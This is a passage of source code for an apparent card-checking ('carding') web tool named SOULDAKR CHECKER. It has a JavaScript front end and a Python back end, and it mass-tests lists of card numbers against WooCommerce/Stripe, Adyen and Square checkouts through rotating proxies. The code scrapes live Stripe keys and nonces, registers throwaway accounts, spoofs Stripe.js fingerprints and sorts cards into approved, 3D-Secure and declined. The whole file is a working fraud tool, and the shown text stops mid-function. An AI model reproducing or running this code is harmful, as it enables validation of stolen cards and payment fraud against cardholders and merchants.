                        <button class="copy-btn" onclick="copyToClipboard('https://souldakr.servepics.com/square?key=souldakr_2026&url=SQUARE_URL&cc=4242424242424242|12|25|123&amount=5')"><i class="fas fa-copy"></i> COPY</button>
                    </div>
                </div>
            </div>
        </div>

        <footer>SOULDAKR © 2026 · <b>Advanced Payment Gateway</b></footer>
    </div>

    <script>
        // ==================== GLOBAL STATE ====================
        let proxyPool = [];
        let workingProxies = [];
        let workingSites = [];
        let currentMassCheck = { running:false, cards:[], currentIndex:0, approved:0, declined:0, threed:0, results:[] };
        let adyenRunning = false;
        let squareRunning = false;

        // ==================== TAB SWITCH ====================
        function switchTab(name, el) {
            document.querySelectorAll('.tab-content').forEach(t => t.style.display = 'none');
            document.querySelectorAll('.tab').forEach(t => t.classList.remove('active'));
            const target = document.getElementById(name + '-tab');
            if (target) target.style.display = 'block';
            if (el) el.classList.add('active');
            if (name === 'mass') updateMassCheckerStatus();
        }

        // ==================== CLIPBOARD ====================
        function copyToClipboard(text) {
            if (navigator.clipboard && navigator.clipboard.writeText) {
                navigator.clipboard.writeText(text).then(() => alert('✅ Copiado')).catch(() => fallbackCopy(text));
            } else fallbackCopy(text);
        }
        function fallbackCopy(text) {
            const ta = document.createElement('textarea');
            ta.value = text; ta.style.position = 'fixed'; ta.style.opacity = '0';
            document.body.appendChild(ta); ta.select(); ta.setSelectionRange(0, 99999);
            try { document.execCommand('copy'); alert('✅ Copiado'); } catch(e) { alert('❌ Error al copiar'); }
            document.body.removeChild(ta);
        }

        // ==================== PROXY ====================
        function parseProxy(proxyString) {
            proxyString = proxyString.trim();
            let proxyType = 'http';
            if (proxyString.match(/^(socks5|socks4|http|https):\/\//i)) {
                proxyType = proxyString.split('://')[0].toLowerCase();
                proxyString = proxyString.split('://')[1];
            }
            let host='', port='', username='', password='';
            let m = proxyString.match(/^([^:@]+):([^@]+)@([^:@]+):(\d+)$/);
            if (m) { username=m[1]; password=m[2]; host=m[3]; port=m[4]; }
            else if ((m = proxyString.match(/^([^:]+):(\d+):([^:]+):(.+)$/))) {
                host=m[1]; port=m[2]; username=m[3]; password=m[4];
            } else if ((m = proxyString.match(/^([^:@]+):(\d+)$/))) {
                host=m[1]; port=m[2];
            }
            if (!host || !port) return null;
            const url = (username && password)
                ? `${proxyType}://${username}:${password}@${host}:${port}`
                : `${proxyType}://${host}:${port}`;
            return { original: proxyString, url, host, port, working:null, responseTime:null };
        }

        async function testProxy(proxy) {
            const start = Date.now();
            try {
                const res = await fetch(`/test_proxy?proxy=${encodeURIComponent(proxy.original)}`);
                let data = {}; try { data = await res.json(); } catch(e) {}
                const rt = Date.now() - start;
                if (res.ok && data.success) { proxy.working = true; proxy.responseTime = rt; }
                else proxy.working = false;
            } catch(e) { proxy.working = false; }
            return proxy;
        }

        async function testAllProxies() {
            const txt = document.getElementById('proxy-input').value;
            const list = txt.split(/\r?\n/).map(p => p.trim()).filter(Boolean).slice(0, 100);
            document.getElementById('p-total').textContent = list.length;
            proxyPool = list.map(parseProxy).filter(Boolean);

            const msg = document.getElementById('proxy-msg');
            let done = 0;
            for (let p of proxyPool) {
                await testProxy(p);
                done++;
                msg.className = 'msg';
                msg.innerHTML = `🔄 Probando proxies... ${done}/${proxyPool.length}`;
            }
            workingProxies = proxyPool.filter(p => p.working).sort((a,b) => a.responseTime - b.responseTime);
            document.getElementById('p-ok').textContent = workingProxies.length;
            document.getElementById('p-bad').textContent = proxyPool.length - workingProxies.length;
            displayProxyList();

            if (workingProxies.length > 0) {
                msg.className = 'msg ok';
                msg.innerHTML = `✅ ${workingProxies.length} proxies funcionando`;
            } else {
                msg.className = 'msg err';
                msg.innerHTML = '❌ Ningún proxy funcionó';
            }
        }

        function displayProxyList() {
            const c = document.getElementById('proxy-list');
            c.innerHTML = '';
            proxyPool.forEach(p => {
                const row = document.createElement('div');
                row.className = 'proxy-row ' + (p.working ? 'ok' : 'bad');
                row.innerHTML = `
                    <div><i class="fas fa-server" style="color:${p.working ? 'var(--green)' : 'var(--red)'}"></i> ${p.host}:${p.port}</div>
                    ${p.working ? `<span class="tag ok">WORKING ${p.responseTime}ms</span>` : `<span class="tag bad">DEAD</span>`}
                `;
                c.appendChild(row);
            });
        }

        function clearProxies() {
            proxyPool = []; workingProxies = [];
            document.getElementById('proxy-input').value = '';
            document.getElementById('proxy-list').innerHTML = '';
            document.getElementById('p-total').textContent = '0';
            document.getElementById('p-ok').textContent = '0';
            document.getElementById('p-bad').textContent = '0';
            const msg = document.getElementById('proxy-msg');
            msg.className = 'msg';
            msg.innerHTML = '⚠️ Agrega y prueba proxies';
        }

        // ==================== SITE TESTER ====================
        async function testSites() {
            if (workingProxies.length === 0) { alert('Necesitas proxies working primero'); return; }
            const sites = document.getElementById('tester-sites').value.trim()
                .split(/\r?\n/).map(s => s.trim()).filter(Boolean).slice(0, 50);
            if (sites.length === 0) { alert('Ingresa al menos un site'); return; }

            document.getElementById('tester-progress').style.display = 'block';
            document.getElementById('tester-results').innerHTML = '';
            createEmptySiteBoxes();

            let working = [], dead = [], done = 0;
            for (let site of sites) {
                const proxy = workingProxies[0];
                try {
                    const res = await fetch(`/test_site?key=souldakr_2026&site=${site}&proxy=${encodeURIComponent(proxy.original)}`);
                    const data = await res.json();
                    if (data.working) {
                        working.push({ domain: site, status: data.status, response: data.response });
                        addSiteToBox('working', site, data.status, data.response);
                    } else {
                        dead.push({ domain: site, status: data.status, response: data.response });
                        addSiteToBox('dead', site, data.status, data.response);
                    }
                } catch(err) {
                    dead.push({ domain: site, status: 'ERROR', response: err.message });
                    addSiteToBox('dead', site, 'ERROR', err.message);
                }
                done++;
                document.getElementById('tester-progress-count').textContent = `${done}/${sites.length}`;
            }

            document.getElementById('tester-progress').style.display = 'none';
            const msg = document.getElementById('tester-msg');
            if (working.length > 0) {
                msg.className = 'msg ok';
                msg.innerHTML = `✅ ${working.length} sites funcionando`;
            } else {
                msg.className = 'msg err';
                msg.innerHTML = '❌ Ningún site funcionó';
            }
            workingSites = working.map(w => ({ domain: w.domain, status: w.status }));
            updateMassCheckerStatus();
        }

        function createEmptySiteBoxes() {
            const c = document.getElementById('tester-results');
            c.innerHTML = `
                <div class="rbox working" id="working-sites-box">
                    <div class="rbox-head">
                        <div class="rbox-title working"><i class="fas fa-check-circle"></i> WORKING SITES (<span id="working-count">0</span>)</div>
                        <button class="copy-btn" onclick="copyBoxContent('working')"><i class="fas fa-copy"></i> COPY</button>
                    </div>
                    <div id="working-content" class="rbox-body"></div>
                </div>
                <div class="rbox dead" id="dead-sites-box">
                    <div class="rbox-head">
                        <div class="rbox-title dead"><i class="fas fa-times-circle"></i> DEAD SITES (<span id="dead-count">0</span>)</div>
                        <button class="copy-btn" onclick="copyBoxContent('dead')"><i class="fas fa-copy"></i> COPY</button>
                    </div>
                    <div id="dead-content" class="rbox-body"></div>
                </div>
            `;
        }

        function addSiteToBox(type, domain, status, response) {
            const c = document.getElementById(type + '-content');
            const cnt = document.getElementById(type + '-count');
            const d = document.createElement('div');
            d.className = 'r-item';
            d.innerHTML = `<div class="lbl">🌐 ${domain}</div><div class="resp">${response || 'No response'}</div><span class="tag ${status === 'LIVE' ? 'ok' : 'bad'}">${status}</span>`;
            c.appendChild(d);
            cnt.textContent = parseInt(cnt.textContent) + 1;
        }

        function clearTesterResults() {
            document.getElementById('tester-results').innerHTML = '';
            document.getElementById('tester-sites').value = '';
            const msg = document.getElementById('tester-msg');
            msg.className = 'msg';
            msg.innerHTML = '⚠️ Prueba proxies primero en PROXY HUB';
            workingSites = [];
            updateMassCheckerStatus();
        }

        // ==================== MASS CHECKER ====================
        function updateMassCheckerStatus() {
            const siteSel = document.getElementById('mass-site-select');
            const proxySel = document.getElementById('mass-proxy-select');
            const ready = document.getElementById('mass-ready');
            const err = document.getElementById('mass-error');

            siteSel.innerHTML = '';
            if (workingSites.length > 0) {
                workingSites.forEach((s, i) => {
                    const o = document.createElement('option');
                    o.value = s.domain;
                    o.textContent = `${s.domain} (${s.status})`;
                    if (i === 0) o.selected = true;
                    siteSel.appendChild(o);
                });
            } else siteSel.innerHTML = '<option value="">No working sites</option>';

            proxySel.innerHTML = '';
            if (workingProxies.length > 0) {
                workingProxies.forEach((p, i) => {
                    const o = document.createElement('option');
                    o.value = p.original;
                    o.textContent = `${p.host}:${p.port} (${p.responseTime}ms)`;
                    if (i === 0) o.selected = true;
                    proxySel.appendChild(o);
                });
            } else proxySel.innerHTML = '<option value="">No working proxies</option>';

            if (workingSites.length > 0 && workingProxies.length > 0) {
                ready.style.display = 'flex'; err.style.display = 'none';
            } else {
                ready.style.display = 'none'; err.style.display = 'flex';
            }
        }

        function createEmptyMassBoxes() {
            document.getElementById('mass-results').innerHTML = `
                <div class="rbox approved">
                    <div class="rbox-head">
                        <div class="rbox-title approved"><i class="fas fa-check-circle"></i> APPROVED (<span id="approved-count">0</span>)</div>
                        <button class="copy-btn" onclick="copyBoxContent('approved')"><i class="fas fa-copy"></i> COPY</button>
                    </div>
                    <div id="approved-content" class="rbox-body"></div>
                </div>
                <div class="rbox threed">
                    <div class="rbox-head">
                        <div class="rbox-title threed"><i class="fas fa-shield-alt"></i> 3D (<span id="threed-count">0</span>)</div>
                        <button class="copy-btn" onclick="copyBoxContent('threed')"><i class="fas fa-copy"></i> COPY</button>
                    </div>
                    <div id="threed-content" class="rbox-body"></div>
                </div>
                <div class="rbox declined">
                    <div class="rbox-head">
                        <div class="rbox-title declined"><i class="fas fa-times-circle"></i> DECLINED (<span id="declined-count">0</span>)</div>
                        <button class="copy-btn" onclick="copyBoxContent('declined')"><i class="fas fa-copy"></i> COPY</button>
                    </div>
                    <div id="declined-content" class="rbox-body"></div>
                </div>
            `;
        }

        function addCardToBox(type, card, response) {
            const c = document.getElementById(type + '-content');
            const cnt = document.getElementById(type + '-count');
            const d = document.createElement('div');
            d.className = 'r-item ' + type + '-item';
            d.innerHTML = `<div>💳 ${card}</div><div class="resp">${response}</div>`;
            c.appendChild(d);
            cnt.textContent = parseInt(cnt.textContent) + 1;
        }

        async function startMassCheck() {
            if (workingSites.length === 0 || workingProxies.length === 0) { alert('Necesitas sites y proxies working'); return; }
            const cards = document.getElementById('mass-cards').value.trim()
                .split(/\r?\n/).map(c => c.trim()).filter(Boolean).slice(0, 1000);
            if (cards.length === 0) { alert('Ingresa al menos una card'); return; }

            currentMassCheck = { running:true, cards, currentIndex:0, approved:0, declined:0, threed:0, results:[] };
            document.getElementById('mass-progress').style.display = 'block';
            document.getElementById('mass-continue-wrap').style.display = 'none';
            document.getElementById('mass-stop-btn').style.display = 'inline-flex';
            document.getElementById('mass-status').innerHTML = '';
            createEmptyMassBoxes();
            document.getElementById('mass-progress-count').textContent = `0/${cards.length}`;
            document.getElementById('mass-progress-bar').style.width = '0%';
            document.getElementById('mass-approved').textContent = '0';
            document.getElementById('mass-declined').textContent = '0';
            document.getElementById('mass-threed').textContent = '0';
            await processNextCard();
        }

        async function processNextCard() {
            if (!currentMassCheck.running) return;
            if (currentMassCheck.currentIndex >= currentMassCheck.cards.length) {
                currentMassCheck.running = false;
                document.getElementById('mass-stop-btn').style.display = 'none';
                document.getElementById('mass-status').innerHTML = '<div class="msg ok">✅ Mass check completado</div>';
                return;
            }
            const card = currentMassCheck.cards[currentMassCheck.currentIndex];
            const site = workingSites[0].domain;
            const proxy = workingProxies[0];
            try {
                const res = await fetch(`/process?key=souldakr_2026&site=${site}&cc=${encodeURIComponent(card)}&proxy=${encodeURIComponent(proxy.original)}`);
                const data = await res.json();
                if (data.Status === 'Approved') {
                    currentMassCheck.approved++;
                    addCardToBox('approved', card, data.Response);
                } else if ((data.Response||'').toLowerCase().includes('3d') || (data.Response||'').toLowerCase().includes('secure')) {
                    currentMassCheck.threed++;
                    addCardToBox('threed', card, data.Response);
                } else {
                    currentMassCheck.declined++;
                    addCardToBox('declined', card, data.Response);
                }
                currentMassCheck.results.push({ card, site, proxy: proxy.original, response: data.Response, status: data.Status });
            } catch(err) {
                currentMassCheck.declined++;
                addCardToBox('declined', card, err.message);
            }
            currentMassCheck.currentIndex++;
            const idx = currentMassCheck.currentIndex;
            document.getElementById('mass-progress-count').textContent = `${idx}/${currentMassCheck.cards.length}`;
            document.getElementById('mass-progress-bar').style.width = `${(idx/currentMassCheck.cards.length)*100}%`;
            document.getElementById('mass-approved').textContent = currentMassCheck.approved;
            document.getElementById('mass-declined').textContent = currentMassCheck.declined;
            document.getElementById('mass-threed').textContent = currentMassCheck.threed;
            setTimeout(processNextCard, 300);
        }

        function stopMassCheck() {
            currentMassCheck.running = false;
            document.getElementById('mass-stop-btn').style.display = 'none';
            document.getElementById('mass-status').innerHTML = '<div class="msg warn">⏸️ Detenido</div>';
            document.getElementById('mass-continue-wrap').style.display = 'block';
        }

        function continueMassCheck() {
            if (workingSites.length === 0 || workingProxies.length === 0) { alert('Necesitas sites y proxies working'); return; }
            document.getElementById('mass-status').innerHTML = '';
            document.getElementById('mass-continue-wrap').style.display = 'none';
            document.getElementById('mass-stop-btn').style.display = 'inline-flex';
            currentMassCheck.running = true;
            processNextCard();
        }

        function clearMassResults() {
            document.getElementById('mass-results').innerHTML = '';
            document.getElementById('mass-cards').value = '';
            document.getElementById('mass-progress').style.display = 'none';
            document.getElementById('mass-continue-wrap').style.display = 'none';
            document.getElementById('mass-stop-btn').style.display = 'none';
            document.getElementById('mass-status').innerHTML = '';
            currentMassCheck = { running:false, cards:[], currentIndex:0, approved:0, declined:0, threed:0, results:[] };
        }

        // ==================== COPY BOX ====================
        function copyBoxContent(type) {
            const map = { working:'working', dead:'dead', approved:'approved', threed:'threed', declined:'declined' };
            const c = document.querySelector(`#${map[type]}-content`);
            if (!c) { alert('No hay items'); return; }
            const items = c.querySelectorAll('.r-item');
            if (items.length === 0) { alert('No hay items'); return; }
            let txt = `=== ${type.toUpperCase()} ===\n\n`;
            items.forEach(i => txt += i.innerText + '\n');
            copyToClipboard(txt);
        }

                // ==================== ADYEN ====================
        async function startAdyen() {
            if (adyenRunning) { alert('Adyen ya en proceso'); return; }
            const url = document.getElementById('ady-url').value.trim();
            const cards = document.getElementById('ady-cards').value.trim()
                .split(/\r?\n/).map(c => c.trim()).filter(Boolean).slice(0, 100);
            if (!url) { alert('Ingresa checkout URL'); return; }
            if (cards.length === 0) { alert('Ingresa al menos una card'); return; }

            adyenRunning = true;
            const prog = document.getElementById('ady-progress');
            const results = document.getElementById('ady-results');
            prog.style.display = 'block';
            results.innerHTML = `
                <div class="rbox threed">
                    <div class="rbox-head"><div class="rbox-title threed"><i class="fas fa-credit-card"></i> ADYEN RESULTS</div></div>
                    <div id="ady-items" class="rbox-body"></div>
                </div>
            `;
            const itemsDiv = document.getElementById('ady-items');
            let done = 0;

            for (let card of cards) {
                if (!adyenRunning) break;
                try {
                    const proxyParam = workingProxies.length > 0 ? `&proxy=${encodeURIComponent(workingProxies[0].original)}` : '';
                    const res = await fetch(`/ady?key=souldakr_2026&url=${encodeURIComponent(url)}&cc=${encodeURIComponent(card)}${proxyParam}`);

                    const rawText = await res.text();
                    let data = {};
                    try {
                        data = JSON.parse(rawText);
                    } catch (parseErr) {
                        data = {
                            status: 'ERROR',
                            response: rawText ? rawText.slice(0, 220) : `HTTP ${res.status} (respuesta no JSON)`
                        };
                    }

                    const st = (data.status || 'UNKNOWN').toString().toUpperCase();
                    const respText = data.response || data.message || data.error || '—';
                    const tagClass = (st === 'CHARGED' || st.includes('APPROVED') || st === 'OK') ? 'ok' : 'bad';

                    const item = document.createElement('div');
                    item.className = 'r-item';
                    item.innerHTML = `<div>💳 ${card}</div><div class="resp">${respText}</div><span class="tag ${tagClass}">${st}</span>`;
                    itemsDiv.appendChild(item);
                } catch(err) {
                    const item = document.createElement('div');
                    item.className = 'r-item';
                    item.innerHTML = `<div>💳 ${card}</div><div class="resp" style="color:var(--red)">${err.message}</div><span class="tag bad">ERROR</span>`;
                    itemsDiv.appendChild(item);
                }
                done++;
                document.getElementById('ady-progress-count').textContent = `${done}/${cards.length}`;
                itemsDiv.scrollTop = itemsDiv.scrollHeight;
            }

            adyenRunning = false;
            prog.style.display = 'none';
        }

        function clearAdyenResults() {
            adyenRunning = false;
            document.getElementById('ady-results').innerHTML = '';
            document.getElementById('ady-cards').value = '';
            document.getElementById('ady-progress').style.display = 'none';
            document.getElementById('ady-progress-count').textContent = '0/0';
        }

        // ==================== SQUARE ====================
        async function startSquare() {
            if (squareRunning) { alert('Square ya en proceso'); return; }
            const url = document.getElementById('square-url').value.trim();
            const amount = document.getElementById('square-amount').value.trim() || '5';
            const zip = document.getElementById('square-zip').value.trim();
            const cards = document.getElementById('square-cards').value.trim()
                .split(/\r?\n/).map(c => c.trim()).filter(Boolean).slice(0, 50);

            if (!url) { alert('Ingresa Square checkout URL'); return; }
            if (cards.length === 0) { alert('Ingresa al menos una card'); return; }

            squareRunning = true;
            const prog = document.getElementById('square-progress');
            const results = document.getElementById('square-results');
            prog.style.display = 'block';
            document.getElementById('square-stop-btn').style.display = 'inline-flex';
            document.getElementById('square-progress-bar').style.width = '0%';
            document.getElementById('square-progress-count').textContent = `0/${cards.length}`;
            results.innerHTML = `
                <div class="rbox approved">
                    <div class="rbox-head">
                        <div class="rbox-title approved"><i class="fas fa-check-circle"></i> APPROVED (<span id="sq-approved-count">0</span>)</div>
                        <button class="copy-btn" onclick="copySquareBox('approved')"><i class="fas fa-copy"></i> COPY</button>
                    </div>
                    <div id="sq-approved-content" class="rbox-body"></div>
                </div>
                <div class="rbox threed">
                    <div class="rbox-head">
                        <div class="rbox-title threed"><i class="fas fa-shield-alt"></i> 3DS / OTHER (<span id="sq-threed-count">0</span>)</div>
                        <button class="copy-btn" onclick="copySquareBox('threed')"><i class="fas fa-copy"></i> COPY</button>
                    </div>
                    <div id="sq-threed-content" class="rbox-body"></div>
                </div>
                <div class="rbox declined">
                    <div class="rbox-head">
                        <div class="rbox-title declined"><i class="fas fa-times-circle"></i> DECLINED (<span id="sq-declined-count">0</span>)</div>
                        <button class="copy-btn" onclick="copySquareBox('declined')"><i class="fas fa-copy"></i> COPY</button>
                    </div>
                    <div id="sq-declined-content" class="rbox-body"></div>
                </div>
            `;

            let done = 0;
            const counts = { approved:0, threed:0, declined:0 };
            for (let card of cards) {
                if (!squareRunning) break;
                try {
                    const proxyParam = workingProxies.length > 0 ? `&proxy=${encodeURIComponent(workingProxies[0].original)}` : '';
                    const zipParam = zip ? `&zip=${encodeURIComponent(zip)}` : '';
                    const res = await fetch(`/square?key=souldakr_2026&url=${encodeURIComponent(url)}&cc=${encodeURIComponent(card)}&amount=${amount}${proxyParam}${zipParam}`);
                    const data = await res.json();
                    const status = (data.status || 'UNKNOWN').toUpperCase();
                    const responseText = data.response || data.message || data.error || '—';
                    let box = 'declined';
                    if (status === 'APPROVED' || status === 'AUTHORIZED') box = 'approved';
                    else if (status === '3DS_REQUIRED' || status === '3DS') box = 'threed';
                    else box = 'declined';
                    counts[box]++;
                    const c = document.getElementById(`sq-${box}-content`);
                    const item = document.createElement('div');
                    item.className = `r-item ${box}-item`;
                    item.innerHTML = `<div>💳 ${card}</div><div class="resp">${responseText}</div><span class="tag ${box==='approved'?'ok':'bad'}">${status}</span>`;
                    c.appendChild(item);
                    document.getElementById(`sq-${box}-count`).textContent = counts[box];
                } catch(err) {
                    counts.declined++;
                    const c = document.getElementById('sq-declined-content');
                    const item = document.createElement('div');
                    item.className = 'r-item declined-item';
                    item.innerHTML = `<div>💳 ${card}</div><div class="resp" style="color:var(--red)">${err.message}</div>`;
                    c.appendChild(item);
                    document.getElementById('sq-declined-count').textContent = counts.declined;
                }
                done++;
                document.getElementById('square-progress-count').textContent = `${done}/${cards.length}`;
                document.getElementById('square-progress-bar').style.width = `${(done/cards.length)*100}%`;
            }
            squareRunning = false;
            document.getElementById('square-stop-btn').style.display = 'none';
        }

        function copySquareBox(type) {
            const c = document.getElementById(`sq-${type}-content`);
            if (!c) { alert('No hay items'); return; }
            const items = c.querySelectorAll('.r-item');
            if (items.length === 0) { alert('No hay items'); return; }
            let txt = `=== SQUARE ${type.toUpperCase()} ===\n\n`;
            items.forEach(i => txt += i.innerText + '\n');
            copyToClipboard(txt);
        }

        function stopSquare() {
            squareRunning = false;
            document.getElementById('square-stop-btn').style.display = 'none';
        }

        function clearSquareResults() {
            squareRunning = false;
            document.getElementById('square-results').innerHTML = '';
            document.getElementById('square-cards').value = '';
            document.getElementById('square-progress').style.display = 'none';
            document.getElementById('square-progress-count').textContent = '0/0';
            document.getElementById('square-stop-btn').style.display = 'none';
        }

        // ==================== INIT ====================
        window.onload = function() {
            console.log('✅ SOULDAKR CHECKER v4 loaded');
            switchTab('proxy', document.querySelector('.tab'));
        };
    </script>
</body>
</html>
"""

# ==================== PROXY FUNCTIONS ====================
def parse_proxy_format(proxy):
    """Parse all proxy formats (http/https/socks4/socks5)"""
    proxy = (proxy or "").strip()
    if not proxy:
        return None

    proxy_type = None
    protocol_match = re.match(r'^(socks5|socks4|http|https)://(.+)$', proxy, re.IGNORECASE)
    if protocol_match:
        proxy_type = protocol_match.group(1).lower()
        proxy = protocol_match.group(2)

    host = port = username = password = ""

    match = re.match(r'^([^:@]+):([^@]+)@([^:@]+):(\d+)$', proxy)
    if match:
        username, password, host, port = match.groups()
    elif re.match(r'^([a-zA-Z0-9\.\-]+):(\d+)@([^:]+):(.+)$', proxy):
        match = re.match(r'^([a-zA-Z0-9\.\-]+):(\d+)@([^:]+):(.+)$', proxy)
        host, port, username, password = match.groups()
    elif re.match(r'^([^:]+):(\d+):([^:]+):(.+)$', proxy):
        match = re.match(r'^([^:]+):(\d+):([^:]+):(.+)$', proxy)
        host, port, username, password = match.groups()
    elif re.match(r'^([^:@]+):(\d+)$', proxy):
        match = re.match(r'^([^:@]+):(\d+)$', proxy)
        host, port = match.groups()
    else:
        return None

    if not host or not port:
        return None

    if not proxy_type:
        socks_ports = {'1080','1081','4145','4153','9050','9051','10808','10809','7890','7891'}
        proxy_type = 'socks5' if str(port) in socks_ports else 'http'

    if username and password:
        if proxy_type in ['socks5', 'socks4']:
            proxy_url = f'{proxy_type}://{username}:{password}@{host}:{port}'
        else:
            proxy_url = f'http://{username}:{password}@{host}:{port}'
    else:
        if proxy_type in ['socks5', 'socks4']:
            proxy_url = f'{proxy_type}://{host}:{port}'
        else:
            proxy_url = f'http://{host}:{port}'

    return {'http': proxy_url, 'https': proxy_url}


def test_proxy(proxy_dict):
    """Test if proxy is working - double check"""
    try:
        response = requests.get('https://api.ipify.org?format=json', proxies=proxy_dict, timeout=8, verify=False)
        if response.status_code == 200:
            return True, response.json().get('ip')
    except Exception as e:
        first_err = str(e)
        try:
            response = requests.get('https://httpbin.org/ip', proxies=proxy_dict, timeout=8, verify=False)
            if response.status_code == 200:
                return True, response.json().get('origin')
        except Exception:
            pass
        return False, first_err
    return False, "No response"


# ==================== STRIPE FUNCTIONS ====================
def get_stripe_key(domain, proxy_dict=None):
    logger.debug(f"Getting Stripe key for domain: {domain}")
    urls_to_try = [
        f"https://{domain}/my-account/add-payment-method/",
        f"https://{domain}/checkout/",
        f"https://{domain}/wp-admin/admin-ajax.php?action=wc_stripe_get_stripe_params",
        f"https://{domain}/?wc-ajax=get_stripe_params"
    ]
    patterns = [
        r'pk_live_[a-zA-Z0-9_]+',
        r'stripe_params[^}]*"key":"(pk_live_[^"]+)"',
        r'wc_stripe_params[^}]*"key":"(pk_live_[^"]+)"',
        r'"publishableKey":"(pk_live_[^"]+)"',
        r'var stripe = Stripe[\'"]((pk_live_[^\'"]+))[\'"]'
    ]
    for url in urls_to_try:
        try:
            response = requests.get(url, headers={'User-Agent': UserAgent().random},
                                    timeout=10, verify=False, proxies=proxy_dict)
            if response.status_code == 200:
                for pattern in patterns:
                    match = re.search(pattern, response.text)
                    if match:
                        key_match = re.search(r'pk_live_[a-zA-Z0-9_]+', match.group(0))
                        if key_match:
                            return key_match.group(0)
        except Exception as e:
            logger.error(f"Error getting Stripe key from {url}: {e}")
            continue
    return None


def extract_nonce_from_page(html_content, domain):
    patterns = [
        r'createAndConfirmSetupIntentNonce["\']?:\s*["\']([^"\']+)["\']',
        r'wc_stripe_create_and_confirm_setup_intent["\']?[^}]*nonce["\']?:\s*["\']([^"\']+)["\']',
        r'name=["\']_ajax_nonce["\'][^>]*value=["\']([^"\']+)["\']',
        r'name=["\']woocommerce-register-nonce["\'][^>]*value=["\']([^"\']+)["\']',
        r'name=["\']woocommerce-login-nonce["\'][^>]*value=["\']([^"\']+)["\']',
        r'var wc_stripe_params = [^}]*"nonce":"([^"]+)"',
        r'var stripe_params = [^}]*"nonce":"([^"]+)"',
        r'nonce["\']?\s*:\s*["\']([a-f0-9]{10})["\']'
    ]
    for pattern in patterns:
        match = re.search(pattern, html_content)
        if match:
            return match.group(1)
    return None


def generate_random_credentials():
    username = ''.join(random.choices(string.ascii_lowercase + string.digits, k=10))
    email = f"{username}@gmail.com"
    password = ''.join(random.choices(string.ascii_letters + string.digits, k=12))
    return username, email, password


def register_account(domain, session, proxy_dict=None):
    try:
        reg_response = session.get(f"https://{domain}/my-account/", verify=False, proxies=proxy_dict)
        reg_nonce_patterns = [
            r'name="woocommerce-register-nonce" value="([^"]+)"',
            r'name=["\']_wpnonce["\'][^>]*value="([^"]+)"',
            r'register-nonce["\']?:\s*["\']([^"\']+)["\']'
        ]
        reg_nonce = None
        for pattern in reg_nonce_patterns:
            match = re.search(pattern, reg_response.text)
            if match:
                reg_nonce = match.group(1)
                break
        if not reg_nonce:
            return False, "Could not extract registration nonce"
        username, email, password = generate_random_credentials()
        reg_data = {
            'username': username, 'email': email, 'password': password,
            'woocommerce-register-nonce': reg_nonce,
            '_wp_http_referer': '/my-account/', 'register': 'Register'
        }
        reg_result = session.post(f"https://{domain}/my-account/", data=reg_data,
                                   headers={'Referer': f'https://{domain}/my-account/'},
                                   verify=False, proxies=proxy_dict)
        if 'Log out' in reg_result.text or 'My Account' in reg_result.text:
            return True, "Registration successful"
        return False, "Registration failed"
    except Exception as e:
        logger.error(f"Registration error: {e}")
        return False, f"Registration error: {str(e)}"


def process_card_enhanced(domain, ccx, proxy_dict=None):
    logger.debug(f"Processing card for domain: {domain}")
    ccx = ccx.strip()
    try:
        n, mm, yy, cvc = ccx.split("|")
    except ValueError:
        return {"Response": "Invalid card format. Use: NUMBER|MM|YY|CVV", "Status": "Declined"}

    if "20" in yy:
        yy = yy.split("20")[1]

    user_agent = UserAgent().random
    stripe_mid = str(uuid.uuid4())
    stripe_sid = str(uuid.uuid4()) + str(int(time.time()))

    session = requests.Session()
    session.headers.update({'User-Agent': user_agent})

    stripe_key = get_stripe_key(domain, proxy_dict)
    if not stripe_key:
        return {"Response": "Site does not have Stripe integration", "Status": "Declined"}

    registered, reg_message = register_account(domain, session, proxy_dict)

    payment_urls = [
        f"https://{domain}/my-account/add-payment-method/",
        f"https://{domain}/checkout/",
        f"https://{domain}/my-account/"
    ]
    nonce = None
    for url in payment_urls:
        try:
            response = session.get(url, timeout=10, verify=False, proxies=proxy_dict)
            if response.status_code == 200:
                nonce = extract_nonce_from_page(response.text, domain)
                if nonce:
                    break
        except Exception as e:
            logger.error(f"Error getting nonce from {url}: {e}")
            continue

    if not nonce:
        return {"Response": "Failed to extract nonce from site", "Status": "Declined"}

    payment_data = {
        'type': 'card',
        'card[number]': n,
        'card[cvc]': cvc,
        'card[exp_year]': yy,
        'card[exp_month]': mm,
        'allow_redisplay': 'unspecified',
        'billing_details[address][country]': 'US',
        'billing_details[address][postal_code]': '10080',
        'billing_details[name]': 'Sahil Pro',
        'pasted_fields': 'number',
        'payment_user_agent': f'stripe.js/{uuid.uuid4().hex[:8]}; stripe-js-v3/{uuid.uuid4().hex[:8]}; payment-element; deferred-intent',
        'referrer': f'https://{domain}',
        'time_on_page': str(int(time.time()) % 100000),
        'key': stripe_key,
        '_stripe_version': '2024-06-20',
        'guid': str(uuid.uuid4()),
        'muid': stripe_mid,
        'sid': stripe_sid
    }

    try:
        pm_response = requests.post(
            'https://api.stripe.com/v1/payment_methods',
            data=payment_data,
            headers={
                'User-Agent': user_agent,
                'accept': 'application/json',
                'content-type': 'application/x-www-form-urlencoded',
                'origin': 'https://js.stripe.com',
                'referer': 'https://js.stripe.com/',
            },
            timeout=15, verify=False, proxies=proxy_dict
        )
        pm_data = pm_response.json()
        if 'id' not in pm_data:
            error_msg = pm_data.get('error', {}).get('message', 'Unknown payment method error')
            return {"Response": error_msg, "Status": "Declined"}
        payment_method_id = pm_data['id']
    except Exception as e:
        return {"Response": f"Payment Method Creation Failed: {str(e)}", "Status": "Declined"}

    endpoints = [
        {'url': f'https://{domain}/', 'params': {'wc-ajax': 'wc_stripe_create_and_confirm_setup_intent'}},
        {'url': f'https://{domain}/wp-admin/admin-ajax.php', 'params': {}},
        {'url': f'https://{domain}/?wc-ajax=wc_stripe_create_and_confirm_setup_intent', 'params': {}}
    ]
    data_payloads = [
        {
            'action': 'wc_stripe_create_and_confirm_setup_intent',
            'wc-stripe-payment-method': payment_method_id,
            'wc-stripe-payment-type': 'card',
            '_ajax_nonce': nonce,
        },
        {
            'action': 'wc_stripe_create_setup_intent',
            'payment_method_id': payment_method_id,
            '_wpnonce': nonce,
        }
    ]

    for endpoint in endpoints:
        for data_payload in data_payloads:
            try:
                setup_response = session.post(
                    endpoint['url'],
                    params=endpoint.get('params', {}),
                    headers={
                        'User-Agent': user_agent,
                        'Referer': f'https://{domain}/my-account/add-payment-method/',
                        'accept': '*/*',
                        'content-type': 'application/x-www-form-urlencoded; charset=UTF-8',
                        'origin': f'https://{domain}',
                        'x-requested-with': 'XMLHttpRequest',
                    },
                    data=data_payload, timeout=15, verify=False, proxies=proxy_dict
                )
                try:
